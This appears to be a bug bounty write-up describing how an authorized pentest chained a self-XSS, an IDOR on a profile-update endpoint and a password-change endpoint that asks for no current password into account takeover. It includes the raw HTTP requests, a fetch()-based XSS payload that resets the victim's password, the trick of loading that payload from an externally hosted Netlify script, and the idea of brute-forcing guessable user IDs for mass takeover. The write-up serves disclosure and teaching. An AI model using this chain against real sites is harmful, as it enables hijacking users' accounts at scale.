# From Self-XSS to Mass Account Takeover

- **Source URL:** https://medium.com/@harshawasthi919/from-self-xss-to-mass-account-takeover-2babbd97a82b
- **Fetched from:** https://medium.com/feed/@harshawasthi919
- **Fetched:** 2026-12-13
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15047 (id 15047)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
Hiii, I am Harsh. In an authorized pentest, I found a critical account takeover vulnerability on a well-known website by chaining a self-XSS, an IDOR, and a business logic flaw.

It all started with a XSS. There was an edit profile functionality that could be used to change account details like name, address, qualification, etc. As usual, I entered a generic XSS payload, \<script>alert(1)\</script>as my name, and it executed and gave me a popup. But at this point, it seemed like self-XSS, because the injected JavaScript was executing in my own profile. So it didn't have any real-world impact at this point.

Upon further testing, I found another vulnerability on the same editProfile endpoint. For updating the profile details, it makes a POST request with all the data for the fields that were updated, along with a unique userId. Here, I found that an IDOR was present, and I was able to change the profile details of another user by changing the userId parameter in the POST body. So here, the IDOR was confirmed. But unfortunately, I was unable to change the email address of the victim user from here, so this also had very little security impact on its own at this point.

**Edit profile endpoint (vulnerable to IDOR via userId):**

POST /updateCandidateCompleteInfo HTTP/1.1

Host: www.example.com

Cookie: JSESSIONID=\<session\_id>;

Content-Type: multipart/form-data; boundary=----geckoformboundaryb9ef6c609c5ce7624ddd38a1f2e14c79

Content-Length: 3617

Origin: https://www.example.com

Connection: keep-alive

------geckoformboundaryb9ef6c609c5ce7624ddd38a1f2e14c79

Content-Disposition: form-data; name="userId"

143079

------geckoformboundaryb9ef6c609c5ce7624ddd38a1f2e14c79

Content-Disposition: form-data; name="title"

Mr

------geckoformboundaryb9ef6c609c5ce7624ddd38a1f2e14c79

Content-Disposition: form-data; name="Name"

Iron Man

------geckoformboundaryb9ef6c609c5ce7624ddd38a1f2e14c79

Content-Disposition: form-data; name="dob"

2026-12-09

------geckoformboundaryb9ef6c609c5ce7624ddd38a1f2e14c79

Content-Disposition: form-data; name="address"

Anonymous City

------geckoformboundaryb9ef6c609c5ce7624ddd38a1f2e14c79

Content-Disposition: form-data; name="mobileNo"

1234554321

------geckoformboundaryb9ef6c609c5ce7624ddd38a1f2e14c79

Content-Disposition: form-data; name="email"

spiderman@example.com

------geckoformboundaryb9ef6c609c5ce7624ddd38a1f2e14c79--

By changing the userId parameter in the body above to another user's ID, I could update that user's profile fields instead of my own, confirming the IDOR.

But by chaining these two vulnerabilities, I was able to inject JavaScript into the victim’s account by changing their name to \<script>alert(1)\</script>, and it executed as expected. But here, session hijacking was not possible, because the session cookie had the HttpOnly flag set to true.

Now I had to find some critical request that I could play on behalf of the victim from my injected JavaScript, and luckily, I found something super interesting.

There was a password change functionality that just took newPassword and confirmNewPassword as the values you wanted to set, and clicking the change password button made a POST request containing a body with newPassword and confirmNewPassword.

**Password reset endpoint:**

POST /resetPassword HTTP/1.1

Host: www.example.com

Cookie: JSESSIONID=\<session\_id>;

Content-Length: 50

Content-Type: application/x-www-form-urlencoded

Password=Harsh%401234&confirmPassword=Harsh%401234

I crafted an XSS payload using fetch() that makes a POST request to the changePassword endpoint, where I added the password I wanted to set on the victim's account in the request body.

**Note:** Here, the browser automatically sends the session cookie along with the request even though the session cookie has HttpOnly set, because the HttpOnly flag only prevents the cookie from being directly accessed from JavaScript, like via document.cookie. But if we call any endpoint using JavaScript functions like fetch or XHR, the browser will automatically attach the cookie in the request header, because it's basically making an HTTP request from the victim's own browser.

But but but, it was not that straightforward. The name field had a limitation of 100 characters, meaning I could only use a payload of less than 100 characters. But it was impossible to pack the payload into less than 100 characters, because it would always have the endpoint name, request method, headers, and body and this collectively made the payload 250+ characters long.

**Full inline payload (too long for the 100-character field):**

`<script>fetch('/resetPassword',{method:'POST',credentials:'same-origin',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'Password=Main@123&confirmPassword=Main@123'});</script>`
The final trick I used was hosting a JS file containing the entire password change payload on Netlify. You can use other free alternatives to Netlify, like GitHub Pages, but Netlify is easier. After hosting my JS file, I called it from \<script src="jsfileurl">\</script>.

**JS code hosted on https://your-project.netlify.app/xss.js:**

`fetch('/resetPassword',{method:'POST',credentials:'same-origin',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'Password=Main@123&confirmPassword=Main@123'});`
At this point, I had almost all the material ready for the account takeover.

Here’s the step-by-step process of the attack:

1. I clicked on edit profile on my own profile page and intercepted the request in Burp.
2. In Burp, I changed the userId parameter to the victim's userId, and in the name parameter, I entered: ***\<script src=”https://your-project.netlify.app/xss.js">\</script>*** , and submitted it. This changed the victim’s name to this JavaScript payload.
3. Now, when the victim opened their profile as usual, it loaded the profile details, including the \<script src="..."> tag, which loaded the hosted JS file in the victim's context — and then it silently changed the victim's password.
4. Now, as an attacker, I entered the victim’s email and the password I had set in the login form, and I got logged in to the victim’s account, resulting in a proper account takeover.

But it’s not just critical — it’s super critical, because in the profile update request, the userId was guessable. If I brute-forced the userId, I would be able to inject my payload into almost every account on the platform, changing the password of each and every user, and also on the login page, **Email Enumeration** vulnerability was present. So here, we could take over the accounts of all users in one shot.
